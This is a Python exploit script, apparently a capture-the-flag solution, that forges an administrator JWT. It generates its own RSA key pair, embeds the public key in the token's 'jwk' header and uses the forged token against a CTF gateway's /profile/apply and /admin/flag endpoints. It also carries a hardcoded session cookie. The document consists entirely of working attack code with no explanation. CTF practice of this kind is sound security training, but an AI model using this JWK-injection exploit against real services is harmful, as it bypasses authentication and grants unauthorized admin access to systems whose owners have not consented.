import jwt
import requests
import json
import base64
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa

# --- CONFIG ---
GATEWAY = "http://gateway.sanchoi.iahn.hanoi.vn:30038"
COOKIES = {
    'FCTF_Auth_Token': 'eyJleHAiOjE3NzU4NzU2NzQsInJvdXRlIjoidGVhbS0xMC05LXdoYXRhYm9yaW5ndGhpbmctMTc3NTg3Mzg2NSJ9.Pq3lcj79e6E2sxnXgZfrLckrDBCsz-v4esZghPISzok'
}

# April 2026
SERVER_NOW = 1775875784 + 1000 

# 1. Generate RSA Key Pair
private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
public_key = private_key.public_key()
numbers = public_key.public_numbers()
n = base64.urlsafe_b64encode(numbers.n.to_bytes((numbers.n.bit_length() + 7) // 8, 'big')).decode().rstrip('=')
e = base64.urlsafe_b64encode(numbers.e.to_bytes((numbers.e.bit_length() + 7) // 8, 'big')).decode().rstrip('=')

jwk = {"kty": "RSA", "use": "sig", "n": n, "e": e, "alg": "RS256"}

# 2. Forge Admin JWT (matching exact iat/exp from original to skip time issues)
payload = {
    "sub": "admin",
    "role": "admin",
    "iat": 1775875429,
    "exp": 1807411429
}
headers = {"jwk": jwk}

private_pem = private_key.private_bytes(
    encoding=serialization.Encoding.PEM,
    format=serialization.PrivateFormat.TraditionalOpenSSL,
    encryption_algorithm=serialization.NoEncryption()
)

forged_jwt = jwt.encode(payload, private_pem, algorithm='RS256', headers=headers)
print(f"[*] Forged JWT: {forged_jwt}")

# 3. GET /profile/apply
r_apply = requests.get(
    f"{GATEWAY}/profile/apply",
    headers={"Authorization": f"Bearer {forged_jwt}"},
    cookies=COOKIES
)

print(f"[*] Apply Status: {r_apply.status_code}")
print(f"[*] Apply Body: {r_apply.text}")
aes_profile = r_apply.headers.get("X-AES-Profile")

if aes_profile:
    print(f"[+] Found AES Profile: {aes_profile}")
    # 4. GET /admin/flag
    r_flag = requests.get(
        f"{GATEWAY}/admin/flag",
        headers={
            "Authorization": f"Bearer {forged_jwt}",
            "X-AES-Profile": aes_profile
        },
        cookies=COOKIES
    )
    print(f"[!!!!] FLAG: {r_flag.text}")
else:
    print("[!] X-AES-Profile not found.")
    print(f"[*] Headers: {json.dumps(dict(r_apply.headers), indent=2)}")
